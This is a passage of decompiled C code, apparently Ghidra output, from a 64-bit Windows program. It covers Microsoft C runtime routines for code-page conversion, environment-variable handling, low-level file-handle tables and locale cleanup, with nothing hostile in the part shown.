           ((param_1 != 0xdeb2 && ((param_1 != 0xdeb3 && (param_1 != 65000)))))))) {
    if (param_1 != 0xfde9) goto LAB_1400151bd;
LAB_1400151f7:
    param_2 = (ulonglong)((uint)param_2 & 8);
    goto LAB_1400151bd;
  }
  param_2 = 0;
LAB_1400151bd:
                    /* WARNING: Could not recover jumptable at 0x0001400151bd. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  MultiByteToWideChar(param_1,param_2);
  return;
}


// Function: FUN_1400151fc

void FUN_1400151fc(uint param_1,uint param_2,undefined8 param_3,undefined4 param_4)

{
  int iVar1;
  uint uVar2;
  bool bVar3;
  undefined4 *in_stack_00000040;
  
  uVar2 = 0;
  if (param_1 < 0xdead) {
    if (param_1 == 0xdeac) goto LAB_14001529c;
    if (0xc433 < param_1) {
      if ((param_1 == 0xc435) || (param_1 == 0xd698)) goto LAB_14001529c;
      iVar1 = param_1 - 0xdeaa;
      goto LAB_14001528d;
    }
    if ((((param_1 == 0xc433) || (param_1 == 0x2a)) || (param_1 == 0xc42c)) ||
       ((param_1 == 0xc42d || (param_1 == 0xc42e)))) goto LAB_14001529c;
    bVar3 = param_1 == 0xc431;
  }
  else {
    if (((((param_1 == 0xdead) || (param_1 == 0xdeae)) || (param_1 == 0xdeaf)) ||
        ((param_1 == 0xdeb0 || (param_1 == 0xdeb1)))) ||
       ((param_1 == 0xdeb2 || (param_1 == 0xdeb3)))) goto LAB_14001529c;
    iVar1 = param_1 - 65000;
LAB_14001528d:
    if (iVar1 == 0) goto LAB_14001529c;
    bVar3 = iVar1 == 1;
  }
  if (!bVar3) {
    uVar2 = param_2 & 0xffffff7f;
  }
LAB_14001529c:
  if ((param_1 - 65000 < 2) && (in_stack_00000040 != (undefined4 *)0x0)) {
    *in_stack_00000040 = 0;
  }
                    /* WARNING: Could not recover jumptable at 0x0001400152d3. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  WideCharToMultiByte(param_1,uVar2,param_3,param_4);
  return;
}


// Function: FUN_1400152dc

LPVOID FUN_1400152dc(void)

{
  WCHAR WVar1;
  int iVar2;
  LPWCH pWVar3;
  longlong lVar4;
  LPVOID pvVar6;
  undefined4 uVar7;
  WCHAR *pWVar8;
  longlong lVar5;
  
  pWVar3 = GetEnvironmentStringsW();
  if (pWVar3 != (LPWCH)0x0) {
    WVar1 = *pWVar3;
    pWVar8 = pWVar3;
    while (WVar1 != L'\0') {
      lVar4 = -1;
      do {
        lVar5 = lVar4;
        lVar4 = lVar5 + 1;
      } while (pWVar8[lVar4] != L'\0');
      pWVar8 = pWVar8 + lVar5 + 2;
      WVar1 = *pWVar8;
    }
    uVar7 = (undefined4)((longlong)pWVar8 + (2 - (longlong)pWVar3) >> 1);
    iVar2 = FUN_1400151fc(0,0,pWVar3,uVar7);
    if (iVar2 != 0) {
      pvVar6 = _malloc_base((longlong)iVar2);
      if (pvVar6 != (LPVOID)0x0) {
        iVar2 = FUN_1400151fc(0,0,pWVar3,uVar7);
        if (iVar2 == 0) {
          FUN_14000f150(pvVar6);
          pvVar6 = (LPVOID)0x0;
        }
        else {
          FUN_14000f150((LPVOID)0x0);
        }
        FreeEnvironmentStringsW(pWVar3);
        return pvVar6;
      }
      FUN_14000f150((LPVOID)0x0);
    }
    FreeEnvironmentStringsW(pWVar3);
  }
  return (LPVOID)0x0;
}


// Function: FUN_1400153ec

byte * FUN_1400153ec(byte *param_1,int param_2)

{
  byte bVar1;
  __acrt_ptd *p_Var2;
  byte *pbVar3;
  longlong lVar4;
  ulonglong uVar5;
  byte *pbVar6;
  longlong *plVar7;
  char *pcVar8;
  undefined8 uVar9;
  LPCWSTR pWVar10;
  longlong *plVar11;
  byte *pbVar12;
  ulonglong uVar13;
  longlong lVar14;
  
  pbVar12 = (byte *)0x0;
  if (param_1 == (byte *)0x0) {
    p_Var2 = FUN_14000f0a0();
    *(undefined4 *)p_Var2 = 0x16;
    return (byte *)0xffffffffffffffff;
  }
  pbVar3 = (byte *)FUN_140006bcc((ulonglong)param_1,'=');
  if ((pbVar3 == (byte *)0x0) || (pbVar3 == param_1)) {
    p_Var2 = FUN_14000f0a0();
    *(undefined4 *)p_Var2 = 0x16;
    FUN_14000f150(param_1);
    return (byte *)0xffffffffffffffff;
  }
  bVar1 = pbVar3[1];
  if (DAT_14004c3a8 == DAT_14004c3c0) {
    DAT_14004c3a8 = FUN_140015744(DAT_14004c3a8);
  }
  if (DAT_14004c3a8 == (longlong *)0x0) {
    if ((param_2 == 0) || (DAT_14004c3b0 == (LPVOID)0x0)) {
      if (bVar1 == 0) goto LAB_1400154a2;
      DAT_14004c3a8 = _calloc_base(1,8);
      FUN_14000f150((LPVOID)0x0);
      if (DAT_14004c3a8 != (longlong *)0x0) {
        if (DAT_14004c3b0 == (LPVOID)0x0) {
          DAT_14004c3b0 = _calloc_base(1,8);
          FUN_14000f150((LPVOID)0x0);
          if (DAT_14004c3b0 == (LPVOID)0x0) goto LAB_14001549e;
        }
LAB_14001553d:
        if (DAT_14004c3a8 != (longlong *)0x0) goto LAB_140015546;
      }
    }
    else {
      lVar4 = FUN_14000de98();
      if (lVar4 != 0) {
        if (DAT_14004c3a8 == DAT_14004c3c0) {
          DAT_14004c3a8 = FUN_140015744(DAT_14004c3a8);
        }
        goto LAB_14001553d;
      }
      p_Var2 = FUN_14000f0a0();
      *(undefined4 *)p_Var2 = 0x16;
    }
  }
  else {
LAB_140015546:
    plVar7 = DAT_14004c3a8;
    uVar13 = (longlong)pbVar3 - (longlong)param_1;
    pbVar6 = (byte *)*DAT_14004c3a8;
    plVar11 = DAT_14004c3a8;
    while (pbVar6 != (byte *)0x0) {
      uVar5 = FUN_140019520(param_1,pbVar6,uVar13);
      if (((int)uVar5 == 0) &&
         ((*(char *)(uVar13 + *plVar11) == '=' || (*(char *)(uVar13 + *plVar11) == '\0')))) {
        uVar13 = (longlong)plVar11 - (longlong)plVar7 >> 3;
        goto LAB_14001558c;
      }
      plVar11 = plVar11 + 1;
      pbVar6 = (byte *)*plVar11;
    }
    uVar13 = -((longlong)plVar11 - (longlong)plVar7 >> 3);
LAB_14001558c:
    pbVar6 = pbVar12;
    if ((-1 < (longlong)uVar13) && (*plVar7 != 0)) {
      FUN_14000f150((LPVOID)plVar7[uVar13]);
      if (bVar1 == 0) {
        for (; plVar7[uVar13] != 0; uVar13 = uVar13 + 1) {
          plVar7[uVar13] = plVar7[uVar13 + 1];
        }
        plVar7 = _recalloc_base(plVar7,uVar13,8);
        FUN_14000f150((LPVOID)0x0);
        pbVar6 = param_1;
        if (plVar7 != (longlong *)0x0) {
          DAT_14004c3a8 = plVar7;
        }
      }
      else {
        plVar7[uVar13] = (longlong)param_1;
      }
LAB_140015654:
      if (param_2 == 0) {
LAB_1400156f4:
        FUN_14000f150(pbVar6);
        return (byte *)0x0;
      }
      lVar4 = -1;
      do {
        lVar14 = lVar4;
        lVar4 = lVar14 + 1;
      } while (param_1[lVar14 + 1] != 0);
      pcVar8 = _calloc_base(lVar14 + 3,1);
      if (pcVar8 == (char *)0x0) {
        FUN_14000f150((LPVOID)0x0);
      }
      else {
        uVar9 = FUN_14000eab0(pcVar8,lVar14 + 3,(longlong)param_1);
        if ((int)uVar9 != 0) {
                    /* WARNING: Subroutine does not return */
          _invoke_watson((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0);
        }
        pbVar3[(longlong)pcVar8 - (longlong)param_1] = 0;
        pWVar10 = FUN_14001aeb4(pcVar8,(char *)(-(ulonglong)(bVar1 != 0) &
                                               (ulonglong)
                                               (pbVar3 + ((longlong)pcVar8 - (longlong)param_1) + 1)
                                               ));
        if ((int)pWVar10 != 0) {
          FUN_14000f150(pcVar8);
          goto LAB_1400156f4;
        }
        p_Var2 = FUN_14000f0a0();
        *(undefined4 *)p_Var2 = 0x2a;
        FUN_14000f150(pcVar8);
        pbVar12 = (byte *)0xffffffff;
      }
      FUN_14000f150(pbVar6);
      return pbVar12;
    }
    if (bVar1 == 0) goto LAB_1400154a2;
    uVar5 = -uVar13 + 2;
    if ((-uVar13 <= uVar5) && (uVar5 < 0x1fffffffffffffff)) {
      plVar7 = _recalloc_base(plVar7,uVar5,8);
      FUN_14000f150((LPVOID)0x0);
      if (plVar7 != (longlong *)0x0) {
        plVar7[-uVar13] = (longlong)param_1;
        plVar7[1 - uVar13] = 0;
        DAT_14004c3a8 = plVar7;
        goto LAB_140015654;
      }
    }
  }
LAB_14001549e:
  pbVar12 = (byte *)0xffffffffffffffff;
LAB_1400154a2:
  FUN_14000f150(param_1);
  return (byte *)((ulonglong)pbVar12 & 0xffffffff);
}


// Function: FUN_140015744

LPVOID FUN_140015744(longlong *param_1)

{
  char *pcVar1;
  longlong *plVar2;
  longlong lVar3;
  LPVOID pvVar4;
  longlong lVar5;
  LPVOID pvVar6;
  undefined8 uVar7;
  longlong lVar8;
  longlong lVar9;
  
  if (param_1 == (longlong *)0x0) {
    pvVar4 = (LPVOID)0x0;
  }
  else {
    lVar8 = 0;
    lVar5 = *param_1;
    plVar2 = param_1;
    while (lVar5 != 0) {
      lVar8 = lVar8 + 1;
      plVar2 = plVar2 + 1;
      lVar5 = *plVar2;
    }
    pvVar4 = _calloc_base(lVar8 + 1,8);
    if (pvVar4 == (LPVOID)0x0) {
LAB_140015823:
                    /* WARNING: Subroutine does not return */
      FUN_14000ea48();
    }
    lVar5 = *param_1;
    if (lVar5 != 0) {
      lVar8 = (longlong)pvVar4 - (longlong)param_1;
      do {
        lVar3 = -1;
        do {
          lVar9 = lVar3;
          lVar3 = lVar9 + 1;
        } while (*(char *)(lVar5 + lVar9 + 1) != '\0');
        pvVar6 = _calloc_base(lVar9 + 2,1);
        *(LPVOID *)(lVar8 + (longlong)param_1) = pvVar6;
        FUN_14000f150((LPVOID)0x0);
        pcVar1 = *(char **)(lVar8 + (longlong)param_1);
        if (pcVar1 == (char *)0x0) goto LAB_140015823;
        uVar7 = FUN_14000eab0(pcVar1,lVar9 + 2,*param_1);
        if ((int)uVar7 != 0) {
                    /* WARNING: Subroutine does not return */
          _invoke_watson((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0);
        }
        param_1 = param_1 + 1;
        lVar5 = *param_1;
      } while (lVar5 != 0);
    }
    FUN_14000f150((LPVOID)0x0);
  }
  return pvVar4;
}


// Function: FUN_140015834

uint FUN_140015834(void)

{
  return *(uint *)(*(longlong *)((longlong)Self + 0x60) + 0xbc) >> 8 & 0xffffff01;
}


// Function: FUN_140015850

uint FUN_140015850(void)

{
  return *(uint *)(*(longlong *)(*(longlong *)((longlong)Self + 0x60) + 0x20) + 8) >> 0x1f;
}


// Function: FUN_140015868

bool FUN_140015868(void)

{
  uint uVar1;
  int local_res8 [8];
  
  local_res8[0] = 0;
  uVar1 = FUN_140015850();
  if ((char)uVar1 == '\0') {
    FUN_14000f394(local_res8);
  }
  return local_res8[0] != 1;
}


// Function: __acrt_lowio_create_handle_array

/* Library Function - Single Match
    __acrt_lowio_create_handle_array
   
   Library: Visual Studio 2019 Release */

undefined8 * __acrt_lowio_create_handle_array(void)

{
  uint uVar1;
  undefined8 *puVar2;
  undefined1 *puVar4;
  undefined8 *puVar5;
  undefined8 *puVar6;
  undefined8 *puVar3;
  
  puVar2 = _calloc_base(0x40,0x48);
  puVar5 = (undefined8 *)0x0;
  if ((puVar2 != (undefined8 *)0x0) && (puVar5 = puVar2, puVar2 != puVar2 + 0x240)) {
    puVar6 = puVar2 + 6;
    do {
      InitializeCriticalSectionEx((LPCRITICAL_SECTION)(puVar6 + -6),4000,0);
      puVar6[-1] = 0xffffffffffffffff;
      puVar4 = (undefined1 *)((longlong)puVar6 + 0xe);
      *(byte *)((longlong)puVar6 + 0xd) = *(byte *)((longlong)puVar6 + 0xd) & 0xf8;
      *puVar6 = 0;
      *(undefined4 *)(puVar6 + 1) = 0xa0a0000;
      *(undefined1 *)((longlong)puVar6 + 0xc) = 10;
      puVar3 = (undefined8 *)0x0;
      do {
        *puVar4 = 0;
        uVar1 = (int)puVar3 + 1;
        puVar3 = (undefined8 *)(ulonglong)uVar1;
        puVar4 = puVar4 + 1;
      } while (uVar1 < 5);
      puVar3 = puVar6 + 3;
      puVar6 = puVar6 + 9;
    } while (puVar3 != puVar2 + 0x240);
  }
  FUN_14000f150((LPVOID)0x0);
  return puVar5;
}


// Function: __acrt_lowio_destroy_handle_array

/* Library Function - Single Match
    __acrt_lowio_destroy_handle_array
   
   Library: Visual Studio 2019 Release */

void __acrt_lowio_destroy_handle_array(LPCRITICAL_SECTION param_1)

{
  LPCRITICAL_SECTION lpCriticalSection;
  
  if (param_1 != (LPCRITICAL_SECTION)0x0) {
    for (lpCriticalSection = param_1;
        lpCriticalSection != (LPCRITICAL_SECTION)&param_1[0x73].LockCount;
        lpCriticalSection = (LPCRITICAL_SECTION)&lpCriticalSection[1].SpinCount) {
      DeleteCriticalSection(lpCriticalSection);
    }
    FUN_14000f150(param_1);
  }
  return;
}


// Function: __acrt_lowio_ensure_fh_exists

/* Library Function - Single Match
    __acrt_lowio_ensure_fh_exists
   
   Library: Visual Studio 2019 Release */

longlong __acrt_lowio_ensure_fh_exists(uint param_1)

{
  int iVar1;
  __acrt_ptd *p_Var2;
  longlong lVar3;
  undefined8 *puVar4;
  longlong lVar5;
  
  if (param_1 < 0x2000) {
    lVar3 = 0;
    __acrt_lock(7);
    lVar5 = lVar3;
    iVar1 = DAT_14004c920;
    while (iVar1 <= (int)param_1) {
      if ((&DAT_14004c520)[lVar5] == 0) {
        puVar4 = __acrt_lowio_create_handle_array();
        (&DAT_14004c520)[lVar5] = puVar4;
        if (puVar4 == (undefined8 *)0x0) {
          lVar3 = 0xc;
          break;
        }
        iVar1 = DAT_14004c920 + 0x40;
        DAT_14004c920 = iVar1;
      }
      lVar5 = lVar5 + 1;
    }
    __acrt_unlock(7);
  }
  else {
    p_Var2 = FUN_14000f0a0();
    *(undefined4 *)p_Var2 = 9;
    FUN_14000eef8();
    lVar3 = 9;
  }
  return lVar3;
}


// Function: FUN_140015a38

void FUN_140015a38(uint param_1)

{
                    /* WARNING: Could not recover jumptable at 0x000140015a58. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  EnterCriticalSection
            ((&DAT_14004c520)[(longlong)(int)param_1 >> 6] + (ulonglong)(param_1 & 0x3f) * 0x48);
  return;
}


// Function: FUN_140015a60

void FUN_140015a60(uint param_1)

{
                    /* WARNING: Could not recover jumptable at 0x000140015a80. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  LeaveCriticalSection
            ((&DAT_14004c520)[(longlong)(int)param_1 >> 6] + (ulonglong)(param_1 & 0x3f) * 0x48);
  return;
}


// Function: FUN_140015a88

undefined8 FUN_140015a88(uint param_1)

{
  int iVar1;
  ulonglong uVar2;
  __acrt_ptd *p_Var3;
  DWORD nStdHandle;
  
  if ((-1 < (int)param_1) && (param_1 < DAT_14004c920)) {
    uVar2 = (ulonglong)(param_1 & 0x3f);
    if (((*(byte *)((&DAT_14004c520)[(ulonglong)(longlong)(int)param_1 >> 6] + 0x38 + uVar2 * 0x48)
         & 1) != 0) &&
       (*(longlong *)
         ((&DAT_14004c520)[(ulonglong)(longlong)(int)param_1 >> 6] + 0x28 + uVar2 * 0x48) != -1)) {
      iVar1 = FUN_14000d774();
      if (iVar1 == 1) {
        if (param_1 == 0) {
          nStdHandle = 0xfffffff6;
        }
        else if (param_1 == 1) {
          nStdHandle = 0xfffffff5;
        }
        else {
          if (param_1 != 2) goto LAB_140015b08;
          nStdHandle = 0xfffffff4;
        }
        SetStdHandle(nStdHandle,(HANDLE)0x0);
      }
LAB_140015b08:
      *(undefined8 *)
       ((&DAT_14004c520)[(ulonglong)(longlong)(int)param_1 >> 6] + 0x28 + uVar2 * 0x48) =
           0xffffffffffffffff;
      return 0;
    }
  }
  p_Var3 = FUN_14000f0a0();
  *(undefined4 *)p_Var3 = 9;
  p_Var3 = FUN_14000f07c();
  *(undefined4 *)p_Var3 = 0;
  return 0xffffffff;
}


// Function: FUN_140015b44

undefined8 FUN_140015b44(uint param_1)

{
  __acrt_ptd *p_Var1;
  
  if (param_1 == 0xfffffffe) {
    p_Var1 = FUN_14000f07c();
    *(undefined4 *)p_Var1 = 0;
    p_Var1 = FUN_14000f0a0();
    *(undefined4 *)p_Var1 = 9;
  }
  else {
    if ((-1 < (int)param_1) && (param_1 < DAT_14004c920)) {
      if ((*(byte *)((&DAT_14004c520)[(ulonglong)(longlong)(int)param_1 >> 6] + 0x38 +
                    (ulonglong)(param_1 & 0x3f) * 0x48) & 1) != 0) {
        return *(undefined8 *)
                ((&DAT_14004c520)[(ulonglong)(longlong)(int)param_1 >> 6] + 0x28 +
                (ulonglong)(param_1 & 0x3f) * 0x48);
      }
    }
    p_Var1 = FUN_14000f07c();
    *(undefined4 *)p_Var1 = 0;
    p_Var1 = FUN_14000f0a0();
    *(undefined4 *)p_Var1 = 9;
    FUN_14000eef8();
  }
  return 0xffffffffffffffff;
}


// Function: __acrt_locale_free_monetary

/* Library Function - Single Match
    __acrt_locale_free_monetary
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

void __acrt_locale_free_monetary(longlong param_1)

{
  if (param_1 != 0) {
    if (*(undefined **)(param_1 + 0x18) != PTR_DAT_14004b908) {
      FUN_14000f150(*(undefined **)(param_1 + 0x18));
    }
    if (*(undefined **)(param_1 + 0x20) != PTR_DAT_14004b910) {
      FUN_14000f150(*(undefined **)(param_1 + 0x20));
    }
    if (*(undefined **)(param_1 + 0x28) != PTR_DAT_14004b918) {
      FUN_14000f150(*(undefined **)(param_1 + 0x28));
    }
    if (*(undefined **)(param_1 + 0x30) != PTR_DAT_14004b920) {
      FUN_14000f150(*(undefined **)(param_1 + 0x30));
    }
    if (*(undefined **)(param_1 + 0x38) != PTR_DAT_14004b928) {
      FUN_14000f150(*(undefined **)(param_1 + 0x38));
    }
    if (*(undefined **)(param_1 + 0x40) != PTR_DAT_14004b930) {
      FUN_14000f150(*(undefined **)(param_1 + 0x40));
    }
    if (*(undefined **)(param_1 + 0x48) != PTR_DAT_14004b938) {
      FUN_14000f150(*(undefined **)(param_1 + 0x48));
    }
    if (*(undefined **)(param_1 + 0x68) != PTR_DAT_14004b958) {
      FUN_14000f150(*(undefined **)(param_1 + 0x68));
    }
    if (*(undefined **)(param_1 + 0x70) != PTR_DAT_14004b960) {
      FUN_14000f150(*(undefined **)(param_1 + 0x70));
    }
    if (*(undefined **)(param_1 + 0x78) != PTR_DAT_14004b968) {
      FUN_14000f150(*(undefined **)(param_1 + 0x78));
    }
    if (*(undefined **)(param_1 + 0x80) != PTR_DAT_14004b970) {
      FUN_14000f150(*(undefined **)(param_1 + 0x80));
    }
    if (*(undefined **)(param_1 + 0x88) != PTR_DAT_14004b978) {
      FUN_14000f150(*(undefined **)(param_1 + 0x88));
    }
    if (*(undefined **)(param_1 + 0x90) != PTR_DAT_14004b980) {
      FUN_14000f150(*(undefined **)(param_1 + 0x90));
    }
  }
  return;
}


// Function: __acrt_locale_free_numeric

/* Library Function - Single Match
    __acrt_locale_free_numeric
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

void __acrt_locale_free_numeric(undefined8 *param_1)

{
  if (param_1 != (undefined8 *)0x0) {
    if ((undefined *)*param_1 != PTR_DAT_14004b8f0) {
      FUN_14000f150((undefined *)*param_1);
    }
    if ((undefined *)param_1[1] != PTR_DAT_14004b8f8) {
      FUN_14000f150((undefined *)param_1[1]);
    }
    if ((undefined *)param_1[2] != PTR_DAT_14004b900) {
      FUN_14000f150((undefined *)param_1[2]);
    }
    if ((undefined *)param_1[0xb] != PTR_DAT_14004b948) {
      FUN_14000f150((undefined *)param_1[0xb]);
    }
    if ((undefined *)param_1[0xc] != PTR_DAT_14004b950) {
      FUN_14000f150((undefined *)param_1[0xc]);
    }
  }
  return;
}


// Function: FUN_140015d4c

void FUN_140015d4c(undefined8 *param_1,longlong param_2)

{
  undefined8 *puVar1;
  
  puVar1 = param_1 + param_2;
  for (; param_1 != puVar1; param_1 = param_1 + 1) {
    FUN_14000f150((LPVOID)*param_1);
  }
  return;
}


// Function: __acrt_locale_free_time

/* Library Function - Single Match
    __acrt_locale_free_time
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

void __acrt_locale_free_time(undefined8 *param_1)

{
  if (param_1 != (undefined8 *)0x0) {
    FUN_140015d4c(param_1,7);
    FUN_140015d4c(param_1 + 7,7);
    FUN_140015d4c(param_1 + 0xe,0xc);
    FUN_140015d4c(param_1 + 0x1a,0xc);
    FUN_140015d4c(param_1 + 0x26,2);
    FUN_14000f150((LPVOID)param_1[0x28]);
    FUN_14000f150((LPVOID)param_1[0x29]);
    FUN_14000f150((LPVOID)param_1[0x2a]);
    FUN_140015d4c(param_1 + 0x2c,7);
    FUN_140015d4c(param_1 + 0x33,7);
    FUN_140015d4c(param_1 + 0x3a,0xc);
    FUN_140015d4c(param_1 + 0x46,0xc);
    FUN_140015d4c(param_1 + 0x52,2);
    FUN_14000f150((LPVOID)param_1[0x54]);
    FUN_14000f150((LPVOID)param_1[0x55]);
    FUN_14000f150((LPVOID)param_1[0x56]);
    FUN_14000f150((LPVOID)param_1[0x57]);
  }
  return;
}


// Function: FUN_140015e88

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */
/* WARNING: Function: __chkstk replaced with injection: alloca_probe */

BOOL FUN_140015e88(__crt_locale_pointers *param_1,DWORD param_2,undefined8 param_3,
                  undefined8 param_4,LPWORD param_5,uint param_6,int param_7)

{
  ulonglong uVar1;
  longlong lVar2;
  int iVar3;
  BOOL BVar4;
  ulonglong uVar5;
  undefined4 *puVar6;
  ulonglong uVar7;
  undefined1 (*lpSrcStr) [32];
  undefined1 *puVar8;
  undefined1 *puVar9;
  BOOL BVar10;
  undefined1 auStack_88 [32];
  undefined8 local_68;
  undefined4 local_60;
  undefined4 local_58 [2];
  longlong local_50;
  longlong local_48;
  char local_38;
  ulonglong local_30;
  
  puVar8 = auStack_88;
  puVar9 = auStack_88;
  local_30 = DAT_14004b040 ^ (ulonglong)local_58;
  _LocaleUpdate::_LocaleUpdate((_LocaleUpdate *)&local_50,param_1);
  if (param_6 == 0) {
    param_6 = *(uint *)(local_48 + 0xc);
  }
  local_60 = 0;
  local_68 = 0;
  iVar3 = FUN_14001516c(param_6,(ulonglong)((-(uint)(param_7 != 0) & 8) + 1));
  if (iVar3 == 0) {
    BVar10 = 0;
    puVar9 = auStack_88;
    goto LAB_140015fde;
  }
  uVar1 = (longlong)iVar3 * 2;
  uVar7 = -(ulonglong)(uVar1 < uVar1 + 0x10) & uVar1 + 0x10;
  if (uVar7 == 0) {
    lpSrcStr = (undefined1 (*) [32])0x0;
LAB_140015fc6:
    BVar10 = 0;
    BVar4 = 0;
    if (lpSrcStr == (undefined1 (*) [32])0x0) goto LAB_140015fde;
  }
  else {
    if (uVar7 < 0x401) {
      uVar5 = uVar7 + 0xf;
      if (uVar5 <= uVar7) {
        uVar5 = 0xffffffffffffff0;
      }
      lVar2 = -(uVar5 & 0xfffffffffffffff0);
      puVar9 = auStack_88 + lVar2;
      puVar8 = auStack_88 + lVar2;
      puVar6 = (undefined4 *)((longlong)local_58 + lVar2);
      lpSrcStr = (undefined1 (*) [32])0x0;
      if (puVar6 == (undefined4 *)0x0) goto LAB_140015fc6;
      *puVar6 = 0xcccc;
LAB_140015f74:
      lpSrcStr = (undefined1 (*) [32])(puVar6 + 4);
      puVar9 = puVar8;
    }
    else {
      puVar6 = _malloc_base(uVar7);
      lpSrcStr = (undefined1 (*) [32])0x0;
      puVar9 = auStack_88;
      if (puVar6 != (undefined4 *)0x0) {
        *puVar6 = 0xdddd;
        goto LAB_140015f74;
      }
    }
    if (lpSrcStr == (undefined1 (*) [32])0x0) goto LAB_140015fc6;
    *(undefined8 *)(puVar9 + -8) = 0x140015f8a;
    FUN_14001d600(lpSrcStr,0,uVar1);
    *(int *)(puVar9 + 0x28) = iVar3;
    *(undefined1 (**) [32])(puVar9 + 0x20) = lpSrcStr;
    *(undefined8 *)(puVar9 + -8) = 0x140015fa6;
    iVar3 = FUN_14001516c(param_6,1);
    if (iVar3 == 0) goto LAB_140015fc6;
    *(undefined8 *)(puVar9 + -8) = 0x140015fc0;
    BVar4 = GetStringTypeW(param_2,(LPCWSTR)lpSrcStr,iVar3,param_5);
  }
  BVar10 = BVar4;
  if (*(int *)(lpSrcStr[-1] + 0x10) == 0xdddd) {
    *(undefined8 *)(puVar9 + -8) = 0x140015fde;
    FUN_14000f150(lpSrcStr[-1] + 0x10);
  }
LAB_140015fde:
  if (local_38 != '\0') {
    *(uint *)(local_50 + 0x3a8) = *(uint *)(local_50 + 0x3a8) & 0xfffffffd;
  }
  *(undefined8 *)(puVar9 + -8) = 0x140015ffd;
  return BVar10;
}


// Function: __acrt_add_locale_ref

/* Library Function - Single Match
    __acrt_add_locale_ref
   
   Libraries: Visual Studio 2017 Release, Visual Studio 2019 Release */

void __acrt_add_locale_ref(longlong param_1)

{
  int *piVar1;
  undefined8 *puVar2;
  longlong lVar3;
  
  LOCK();
  *(int *)(param_1 + 0x10) = *(int *)(param_1 + 0x10) + 1;
  UNLOCK();
  piVar1 = *(int **)(param_1 + 0xe0);
  if (piVar1 != (int *)0x0) {
    LOCK();
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  piVar1 = *(int **)(param_1 + 0xf0);
  if (piVar1 != (int *)0x0) {
    LOCK();
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  piVar1 = *(int **)(param_1 + 0xe8);
  if (piVar1 != (int *)0x0) {
    LOCK();
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  piVar1 = *(int **)(param_1 + 0x100);
  if (piVar1 != (int *)0x0) {
    LOCK();
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  puVar2 = (undefined8 *)(param_1 + 0x38);
  lVar3 = 6;
  do {
    if (((undefined *)puVar2[-2] != &DAT_14004b3a8) &&
       (piVar1 = (int *)*puVar2, piVar1 != (int *)0x0)) {
      LOCK();
      *piVar1 = *piVar1 + 1;
      UNLOCK();
    }
    if ((puVar2[-3] != 0) && (piVar1 = (int *)puVar2[-1], piVar1 != (int *)0x0)) {
      LOCK();
      *piVar1 = *piVar1 + 1;
      UNLOCK();
    }
    puVar2 = puVar2 + 4;
    lVar3 = lVar3 + -1;
  } while (lVar3 != 0);
  __acrt_locale_add_lc_time_reference(*(undefined ***)(param_1 + 0x120));
  return;
}


// Function: __acrt_free_locale

/* Library Function - Single Match
    __acrt_free_locale
   
   Libraries: Visual Studio 2017 Release, Visual Studio 2019 Release */

void __acrt_free_locale(LPVOID param_1)

{
  int *piVar1;
  longlong lVar2;
  undefined8 *puVar3;
  undefined8 *puVar4;
  
  if ((((*(undefined ***)((longlong)param_1 + 0xf8) != (undefined **)0x0) &&
       (*(undefined ***)((longlong)param_1 + 0xf8) != &PTR_DAT_14004b8f0)) &&
      (*(int **)((longlong)param_1 + 0xe0) != (int *)0x0)) &&
     (**(int **)((longlong)param_1 + 0xe0) == 0)) {
    piVar1 = *(int **)((longlong)param_1 + 0xf0);
    if ((piVar1 != (int *)0x0) && (*piVar1 == 0)) {
      FUN_14000f150(piVar1);
      __acrt_locale_free_monetary(*(longlong *)((longlong)param_1 + 0xf8));
    }
    piVar1 = *(int **)((longlong)param_1 + 0xe8);
    if ((piVar1 != (int *)0x0) && (*piVar1 == 0)) {
      FUN_14000f150(piVar1);
      __acrt_locale_free_numeric(*(undefined8 **)((longlong)param_1 + 0xf8));
    }
    FUN_14000f150(*(LPVOID *)((longlong)param_1 + 0xe0));
    FUN_14000f150(*(LPVOID *)((longlong)param_1 + 0xf8));
  }
  if ((*(int **)((longlong)param_1 + 0x100) != (int *)0x0) &&
     (**(int **)((longlong)param_1 + 0x100) == 0)) {
    FUN_14000f150((LPVOID)(*(longlong *)((longlong)param_1 + 0x108) + -0xfe));
    FUN_14000f150((LPVOID)(*(longlong *)((longlong)param_1 + 0x110) + -0x80));
    FUN_14000f150((LPVOID)(*(longlong *)((longlong)param_1 + 0x118) + -0x80));
    FUN_14000f150(*(LPVOID *)((longlong)param_1 + 0x100));
  }
  __acrt_locale_free_lc_time_if_unreferenced(*(undefined ***)((longlong)param_1 + 0x120));
  puVar3 = (undefined8 *)((longlong)param_1 + 0x128);
  lVar2 = 6;
  puVar4 = (undefined8 *)((longlong)param_1 + 0x38);
  do {
    if ((((undefined *)puVar4[-2] != &DAT_14004b3a8) &&
        (piVar1 = (int *)*puVar4, piVar1 != (int *)0x0)) && (*piVar1 == 0)) {
      FUN_14000f150(piVar1);
      FUN_14000f150((LPVOID)*puVar3);
    }
    if (((puVar4[-3] != 0) && (piVar1 = (int *)puVar4[-1], piVar1 != (int *)0x0)) && (*piVar1 == 0))
    {
      FUN_14000f150(piVar1);
    }
    puVar3 = puVar3 + 1;
    puVar4 = puVar4 + 4;
    lVar2 = lVar2 + -1;
  } while (lVar2 != 0);
  FUN_14000f150(param_1);
  return;
}


// Function: __acrt_locale_add_lc_time_reference

/* Library Function - Single Match
    __acrt_locale_add_lc_time_reference
   
   Libraries: Visual Studio 2015 Release, Visual Studio 2017 Release, Visual Studio 2019 Release */

int __acrt_locale_add_lc_time_reference(undefined **param_1)

{
  int *piVar1;
  int iVar2;
  
  if ((param_1 != (undefined **)0x0) && (param_1 != &PTR_DAT_1400211b0)) {
    LOCK();
    piVar1 = (int *)((longlong)param_1 + 0x15c);
    iVar2 = *piVar1;
    *piVar1 = *piVar1 + 1;
    UNLOCK();
    return iVar2 + 1;
  }
